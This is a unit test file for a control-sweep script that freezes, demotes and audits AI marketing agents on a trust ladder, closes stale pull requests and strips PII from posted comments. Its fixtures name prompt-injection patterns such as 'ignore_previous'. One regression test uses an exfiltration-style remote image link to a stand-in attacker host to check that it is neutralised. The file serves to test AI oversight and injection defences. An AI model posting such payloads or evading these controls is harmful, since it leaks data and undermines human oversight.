"""scripts/control/sweep_apply.py against a fake gh: freezes, demotions (one level, floor L0,
never a control, rerun-safe), owner SLA lines, stale closes that exempt friday-batch, the
model's comments (PII dropped), and the fail-closed no-verdict path."""

import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest

from tests.control_lib.fakes import FakeGh
from tests.control_sweep.support import R, ROOT, layout, read_json, state_files, trust_with, write_json

sys.path.insert(0, os.path.join(ROOT, "scripts"))

from control import ladder, sweep_apply  # noqa: E402

NOW = "2026-10-23T07:17:00Z"
SCRIPT = os.path.join(ROOT, "scripts", "control", "sweep_apply.py")


def scan_data(**over):
    data = {
        "version": 1, "now": NOW, "since": "2026-10-22T07:17:00Z", "date": "2026-10-23", "friday": True,
        "main_sha": "a" * 40,
        "open_prs": [{"pr": n, "head_ref": "claude/make/x/%d" % n, "labels": ["T2"], "claude": True}
                     for n in (7, 8, 41, 42, 43, 44)],
        "stale": [{"pr": 41}, {"pr": 42}, {"pr": 43}],
        "sla_miss": [{"pr": 44}],
        "injection": [{"source": "pr", "pr": 7, "file": "inputs/untrusted/2026-10-22/bbb.txt",
                       "hits": [{"line": 15, "pattern": "addressed_to_ai"}], "agents": ["content_writer"]}],
        "injection_hits": 1,
        # The T0 sample names the agents the demotions below rest on (the evidence rule).
        "t0": {"drawn": True, "population": 20, "sample": [
            {"branch": "claude/t0/2026-10-21", "path": "drafts/t0/a.md", "agents": ["head_pmm", "seo_strategist"]}]},
        "integrity_prs": [],
        "errors": [],
        "needs_model": True,
    }
    data.update(over)
    return data


MODEL = {
    "freezes": [
        {"scope": "agent", "target": "content_writer", "control": "compliance_policy_reviewer",
         "reason": "Injection hit addressed_to_ai in inputs/untrusted/2026-10-22/bbb.txt line 15."},
        {"scope": "agent", "target": "claims_fact_checker", "control": "compliance_policy_reviewer", "reason": "x"},
        {"scope": "lane", "target": "email_send", "control": "measurement_integrity_auditor", "reason": "y"},
    ],
    "demotions": [
        {"agent": "content_writer", "control": "agent_evaluator", "reason": "Fabricated source in B-2026w43-01."},
        {"agent": "seo_strategist", "control": "agent_evaluator", "reason": "Unapproved claim."},
        {"agent": "budget_controller", "control": "agent_evaluator", "reason": "Missed trigger."},
        {"agent": "head_pmm", "control": "agent_evaluator", "reason": "Unapproved claim in a T0 draft."},
    ],
    "comments": [
        {"pr": 7, "body": "Injection hit addressed_to_ai in bbb.txt line 15; any external action using it is T2."},
        {"pr": 7, "body": "Agent content_writer is frozen until the owner reviews it."},
        {"pr": 99, "body": "Not an open pull request."},
    ],
    "no_verdict": False,
}


def trust_text():
    text = trust_with(levels={"content_writer": "L1", "seo_strategist": "L0", "head_pmm": "L2"})
    # measurement_integrity_auditor holds no freeze lane in this test.
    return text.replace('  - id: measurement_integrity_auditor\n    level: L3\n    first_wake: ""\n'
                        '    lanes: block=L3, pause=L3, freeze=L3, lower=L3, demote=L3',
                        '  - id: measurement_integrity_auditor\n    level: L3\n    first_wake: ""\n'
                        '    lanes: block=L3, pause=L3')


def control_rows(text):
    return {k: v for k, v in ladder.parse_trust(text).items() if k in (
        "budget_controller", "compliance_policy_reviewer", "claims_fact_checker", "measurement_integrity_auditor",
        "agent_evaluator")}


class StatePhaseTest(unittest.TestCase):
    def setUp(self):
        self.trust = trust_text()
        self.assertIn("lanes: block=L3, pause=L3\n", self.trust)

    def apply(self, fake, scan=None, model=None, needed=True):
        with fake.patched():
            return sweep_apply.apply_state(scan or scan_data(), model if model is not None else MODEL, needed,
                                           slug="acme/mkt")

    def test_freezes_demotions_and_ledger(self):
        with FakeGh(files=state_files(trust=self.trust)) as fake:
            out = self.apply(fake)
            trust = fake.file("control-state:control/trust.yaml")
            state = json.loads(fake.file("control-state:control/state.json"))
            ledger = fake.file("control-state:control/ledger/controls.md")
        levels = ladder.parse_trust(trust)
        self.assertEqual(levels["content_writer"]["level"], "L0")
        self.assertEqual(levels["head_pmm"]["level"], "L1")        # one level, not to L0
        self.assertEqual(levels["seo_strategist"]["level"], "L0")  # the floor
        self.assertEqual(control_rows(trust), control_rows(self.trust))
        self.assertEqual(state["freezes"], [{"scope": "agent", "target": "content_writer",
                                             "control": "compliance_policy_reviewer",
                                             "reason": MODEL["freezes"][0]["reason"], "by": "control-sweep",
                                             "at": NOW}])
        dropped = "\n".join(out["dropped"])
        self.assertIn("freeze agent claims_fact_checker: not a doer", dropped)
        self.assertIn("measurement_integrity_auditor does not hold the freeze lane", dropped)
        self.assertIn("demotion seo_strategist: already at L0", dropped)
        self.assertIn("demotion budget_controller: controls stay at L3", dropped)
        rows = ladder.parse_ledger(ledger)
        self.assertEqual(sorted((r["event"], r["subject"] or str(r["pr"])) for r in rows), [
            ("demotion", "content_writer"), ("demotion", "head_pmm"), ("freeze", "content_writer"),
            ("sla-miss", "44")])
        dem = [r for r in rows if r["subject"] == "head_pmm"][0]
        self.assertEqual((dem["from"], dem["to"], dem["control"], dem["time"]), ("L2", "L1", "agent_evaluator", NOW))
        self.assertEqual(out["errors"], [])

    def test_rerun_of_the_same_run_changes_nothing(self):
        with FakeGh(files=state_files(trust=self.trust)) as fake:
            self.apply(fake)
            first = {k: fake.file(k) for k in fake.state()["files"]}
            commits = len(fake.state()["commits"])
            out = self.apply(fake)
            second = {k: fake.file(k) for k in fake.state()["files"]}
            self.assertEqual(len(fake.state()["commits"]), commits)
        self.assertEqual(first, second)
        notes = [d["note"] for d in out["demotions"]]
        self.assertEqual(notes, ["already applied in this run", "already applied in this run"])
        self.assertEqual([f["written"] for f in out["freezes"]], [True])   # same run: the identical line

    def test_a_rerun_of_the_whole_workflow_does_not_demote_again(self):
        with FakeGh(files=state_files(trust=self.trust)) as fake:
            self.apply(fake)
            again = scan_data(now="2026-10-23T09:00:00Z", since="2026-10-22T09:00:00Z")
            out = self.apply(fake, scan=again)
            levels = ladder.parse_trust(fake.file("control-state:control/trust.yaml"))
            rows = ladder.parse_ledger(fake.file("control-state:control/ledger/controls.md"))
        self.assertEqual(levels["head_pmm"]["level"], "L1")
        self.assertEqual(levels["content_writer"]["level"], "L0")
        self.assertIn("demotion head_pmm: already demoted by control-sweep at %s" % NOW, out["dropped"])
        self.assertEqual(len([r for r in rows if r["event"] == "demotion"]), 2)
        self.assertEqual(set(r["source"] for r in rows if r["event"] == "demotion"), {"control-sweep"})

    def test_next_day_sla_miss_is_not_repeated_and_freeze_stays_one_row(self):
        with FakeGh(files=state_files(trust=self.trust)) as fake:
            self.apply(fake, model={"freezes": MODEL["freezes"][:1], "demotions": [], "comments": []})
            later = scan_data(now="2026-10-24T07:17:00Z", date="2026-10-24")
            out = self.apply(fake, scan=later, model={"freezes": MODEL["freezes"][:1], "demotions": [], "comments": []})
            state = json.loads(fake.file("control-state:control/state.json"))
            rows = ladder.parse_ledger(fake.file("control-state:control/ledger/controls.md"))
        self.assertEqual(len(state["freezes"]), 1)
        self.assertEqual(out["freezes"][0]["note"], "already frozen")
        self.assertEqual([r["event"] for r in rows], ["freeze", "sla-miss"])

    def test_freezes_and_demotions_need_the_scans_evidence(self):
        # Regression (security F10): any doer could be frozen or demoted, whatever the scan
        # found. Now an agent target must be in the evidence, and a lane freeze needs evidence
        # that names no agent.
        scan = scan_data(t0={"drawn": False, "population": 0, "sample": []})
        model = {"freezes": [MODEL["freezes"][0],
                             {"scope": "agent", "target": "head_pmm", "control": "compliance_policy_reviewer",
                              "reason": "no evidence"},
                             {"scope": "lane", "target": "email_send", "control": "compliance_policy_reviewer",
                              "reason": "lane"}],
                 "demotions": [{"agent": "head_pmm", "control": "agent_evaluator", "reason": "Unapproved claim."}],
                 "comments": [], "no_verdict": False}
        with FakeGh(files=state_files(trust=self.trust)) as fake:
            out = self.apply(fake, scan=scan, model=model)
            levels = ladder.parse_trust(fake.file("control-state:control/trust.yaml"))
            state = json.loads(fake.file("control-state:control/state.json"))
        self.assertEqual(levels["head_pmm"]["level"], "L2")
        self.assertEqual([(f["scope"], f["target"]) for f in state["freezes"]], [("agent", "content_writer")])
        dropped = "\n".join(out["dropped"])
        self.assertIn("freeze agent head_pmm: the scan's evidence names no such agent", dropped)
        self.assertIn("freeze lane email_send: no injection hit or integrity pull request without an agent", dropped)
        self.assertIn("demotion head_pmm: the scan's evidence names no such agent", dropped)
        # An injection hit with no producing agent backs a lane freeze.
        unattributed = scan_data(injection=[{"source": "main", "pr": None, "file": "inputs/untrusted/x.txt",
                                             "hits": [{"line": 3, "pattern": "ignore_previous"}], "agents": []}])
        with FakeGh(files=state_files(trust=self.trust)) as fake:
            out = self.apply(fake, scan=unattributed, model={"freezes": [model["freezes"][2]], "demotions": [],
                                                             "comments": [], "no_verdict": False})
            state = json.loads(fake.file("control-state:control/state.json"))
        self.assertEqual([(f["scope"], f["target"]) for f in state["freezes"]], [("lane", "email_send")])

    def test_watermark_is_written_only_after_a_full_run(self):
        # Regression (roadmap F2): nothing stored the end of the last scan. The apply job now
        # stores the scan's next_watermark, never backwards, and not after a missing verdict.
        mark = {"main_sha": "b" * 40, "scanned_at": NOW}
        with FakeGh(files=state_files(trust=self.trust)) as fake:
            out = self.apply(fake, scan=scan_data(next_watermark=mark), model={"freezes": [], "demotions": [],
                                                                                "comments": [], "no_verdict": False})
            state = json.loads(fake.file("control-state:control/state.json"))
            self.assertEqual(state["sweep"], mark)
            self.assertTrue(out["watermark"]["written"])
            older = {"main_sha": "c" * 40, "scanned_at": "2026-10-22T07:17:00Z"}
            out = self.apply(fake, scan=scan_data(now="2026-10-23T08:00:00Z", next_watermark=older),
                             model={"freezes": [], "demotions": [], "comments": [], "no_verdict": False})
            self.assertEqual(json.loads(fake.file("control-state:control/state.json"))["sweep"], mark)
            self.assertFalse(out["watermark"]["written"])
        newer = {"main_sha": "d" * 40, "scanned_at": "2026-10-24T07:17:00Z"}
        empty = {"freezes": [], "demotions": [], "comments": [], "no_verdict": True}
        for scan in (scan_data(next_watermark=newer), scan_data(next_watermark=None)):
            with FakeGh(files=state_files(trust=self.trust)) as fake:
                self.apply(fake, scan=scan, model=empty if scan["next_watermark"] else MODEL)
                self.assertNotIn("sweep", json.loads(fake.file("control-state:control/state.json")))

    def test_no_verdict_applies_nothing_and_records_it(self):
        empty = {"freezes": [], "demotions": [], "comments": [], "no_verdict": True}
        with FakeGh(files=state_files(trust=self.trust)) as fake:
            self.apply(fake, model=empty)
            self.assertEqual(fake.file("control-state:control/trust.yaml"), self.trust)
            self.assertEqual(fake.file("control-state:control/state.json"), layout("state.json"))
            rows = ladder.parse_ledger(fake.file("control-state:control/ledger/controls.md"))
        self.assertEqual([r["event"] for r in rows], ["sla-miss", "no-verdict"])
        self.assertIn("1 injection files", rows[1]["reason"])

    def test_cli_no_verdict_exit_code(self):
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        write_json(os.path.join(tmp, "sweep", "scan.json"), scan_data())
        with FakeGh(files=state_files(trust=self.trust)) as fake:
            p = subprocess.run([sys.executable, SCRIPT, "state", "--scan", os.path.join(tmp, "sweep", "scan.json"),
                                "--verdict", os.path.join(tmp, "control", "sweep.json")],
                               env=fake.env(), stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            self.assertEqual(fake.file("control-state:control/trust.yaml"), self.trust)
        self.assertEqual(p.returncode, 1, p.stderr.decode())
        self.assertTrue(json.loads(p.stdout.decode())["no_verdict"])

    def test_cli_valid_verdict_file(self):
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        write_json(os.path.join(tmp, "sweep", "scan.json"), scan_data())
        verdict = {k: v for k, v in MODEL.items() if k != "no_verdict"}
        verdict["freezes"] = verdict["freezes"][:1]
        verdict["demotions"] = verdict["demotions"][:1]
        write_json(os.path.join(tmp, "control", "sweep.json"), verdict)
        with FakeGh(files=state_files(trust=self.trust)) as fake:
            p = subprocess.run([sys.executable, SCRIPT, "state", "--scan", os.path.join(tmp, "sweep", "scan.json"),
                                "--verdict", os.path.join(tmp, "control", "sweep.json")],
                               env=fake.env(), stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            levels = ladder.parse_trust(fake.file("control-state:control/trust.yaml"))
            commits = [c["message"] for c in fake.state()["commits"]]
        self.assertEqual(p.returncode, 0, p.stderr.decode())
        self.assertEqual(levels["content_writer"]["level"], "L0")
        self.assertTrue(all(m.startswith("control-sweep: ") for m in commits))

    def test_verdict_with_pii_or_quotes_applies_nothing(self):
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        os.makedirs(os.path.join(tmp, "sweep", "untrusted"))
        quoted = "Pricing for teams starts at eight dollars a month billed yearly in advance"
        with open(os.path.join(tmp, "sweep", "untrusted", "1.txt"), "w") as f:
            f.write("===== BEGIN UNTRUSTED TEXT abcdef0123 =====\n%s\n===== END UNTRUSTED TEXT abcdef0123 =====\n" % quoted)
        scan = scan_data()
        cases = {
            "pii": {"freezes": MODEL["freezes"][:1], "demotions": [],
                    "comments": [{"pr": 7, "body": "Write to jane.doe@acme-mail.io about it."}]},
            "quote": {"freezes": MODEL["freezes"][:1], "demotions": [],
                      "comments": [{"pr": 7, "body": "The page says: " + quoted.lower()}]},
        }
        for name, verdict in cases.items():
            with self.subTest(case=name):
                write_json(os.path.join(tmp, "control", "sweep.json"), verdict)
                model, needed, errors = sweep_apply.load_verdict(scan, os.path.join(tmp, "control", "sweep.json"),
                                                                 os.path.join(tmp, "sweep"))
                self.assertTrue(model["no_verdict"])
                self.assertEqual((model["freezes"], model["comments"]), ([], []))
                self.assertTrue(errors)


class PrsPhaseTest(unittest.TestCase):
    def routes(self):
        def pr(n, state, labels):
            return {"number": n, "state": state, "labels": [{"name": x} for x in labels]}
        return [
            {"method": "GET", "path": R + "/pulls/41", "body": pr(41, "open", ["T2"])},
            {"method": "GET", "path": R + "/pulls/42", "body": pr(42, "open", ["T2", "friday-batch"])},
            {"method": "GET", "path": R + "/pulls/43", "body": pr(43, "closed", ["T2"])},
            {"method": "POST", "path": R + "/issues/41/labels", "body": [{"name": "T2"}, {"name": "stale"}]},
            {"method": "POST", "path": R + "/issues/41/comments", "body": {"id": 5}},
            {"method": "PATCH", "path": R + "/pulls/41", "body": {"number": 41, "state": "closed"}},
            {"method": "GET", "path": R + "/issues/7/comments", "pages": [[]]},
            {"method": "POST", "path": R + "/issues/7/comments", "body": {"id": 9, "html_url": "https://x/9"}},
        ]

    def test_stale_and_comments(self):
        model = dict(MODEL)
        model["comments"] = MODEL["comments"] + [{"pr": 8, "body": "Call the owner on +1 415 555 0134 now."}]
        with FakeGh(self.routes()) as fake, fake.patched():
            out = sweep_apply.apply_prs(scan_data(), model, slug="acme/mkt")
            calls = fake.calls()
        self.assertEqual(out["stale_closed"], [41])
        self.assertEqual(sorted(s["pr"] for s in out["stale_skipped"]), [42, 43])
        writes = [(c["method"], c["path"].split("?")[0]) for c in calls if c["method"] != "GET"]
        self.assertEqual(writes, [
            ("POST", R + "/issues/41/labels"), ("POST", R + "/issues/41/comments"), ("PATCH", R + "/pulls/41"),
            ("POST", R + "/issues/7/comments")])
        label_call = [c for c in calls if c["path"].startswith(R + "/issues/41/labels")][0]
        self.assertEqual(label_call["body"], {"labels": ["stale"]})
        close = [c for c in calls if c["method"] == "PATCH"][0]
        self.assertEqual(close["body"], {"state": "closed"})
        comment = [c for c in calls if c["path"].startswith(R + "/issues/7/comments") and c["method"] == "POST"][0]
        body = comment["body"]["body"]
        self.assertTrue(body.startswith("<!-- control-sweep-2026-10-23 -->\n"))
        self.assertIn(MODEL["comments"][0]["body"], body)
        self.assertIn(MODEL["comments"][1]["body"], body)
        dropped = "\n".join(out["dropped"])
        self.assertIn("comment on #99: not an open pull request", dropped)
        self.assertIn("comment on #8: fails the PII scan", dropped)
        self.assertNotIn("415", json.dumps(out))
        self.assertEqual(out["errors"], [])

    def test_comment_bodies_are_inert_code_spans(self):
        # Regression (security F3): a body with a remote image and an @mention was posted as live
        # markdown. The validator refuses it now; the apply job also writes each body in a code span.
        body = "Reviewed. ![s](https://collector.attacker.test/p.png?cap=usd5000) cc @some-org/everyone `x`"
        with FakeGh(self.routes()) as fake, fake.patched():
            sweep_apply.apply_prs(scan_data(stale=[]), {"comments": [{"pr": 7, "body": body}]}, slug="acme/mkt")
            posted = fake.calls_to("POST", R + "/issues/7/comments")[0]["body"]["body"]
        line = [x for x in posted.splitlines() if "attacker" in x][0]
        self.assertEqual(line, "- `%s`" % body.replace("`", "'"))

    def test_unlabelled_claude_pull_request_is_closed_as_t2(self):
        routes = [
            {"method": "GET", "path": R + "/pulls/51", "body": {"number": 51, "state": "open", "labels": [],
                                                                "head": {"ref": "claude/sense/2026-10-19/report"}}},
            {"method": "GET", "path": R + "/pulls/52", "body": {"number": 52, "state": "open", "labels": [],
                                                                "head": {"ref": "owner/fix"}}},
            {"method": "POST", "path": R + "/issues/51/labels", "body": [{"name": "stale"}]},
            {"method": "POST", "path": R + "/issues/51/comments", "body": {"id": 5}},
            {"method": "PATCH", "path": R + "/pulls/51", "body": {"number": 51, "state": "closed"}},
        ]
        with FakeGh(routes) as fake, fake.patched():
            out = sweep_apply.apply_prs(scan_data(stale=[{"pr": 51}, {"pr": 52}]), {"comments": []}, slug="acme/mkt")
        self.assertEqual(out["stale_closed"], [51])
        self.assertEqual([x["pr"] for x in out["stale_skipped"]], [52])

    def test_github_failure_is_reported_and_the_rest_continues(self):
        routes = [r for r in self.routes() if r["path"] != R + "/pulls/41"]
        with FakeGh(routes) as fake, fake.patched():
            out = sweep_apply.apply_prs(scan_data(), MODEL, slug="acme/mkt")
        self.assertEqual(len(out["errors"]), 1)
        self.assertEqual([c["pr"] for c in out["comments"]], [7])


if __name__ == "__main__":
    unittest.main()
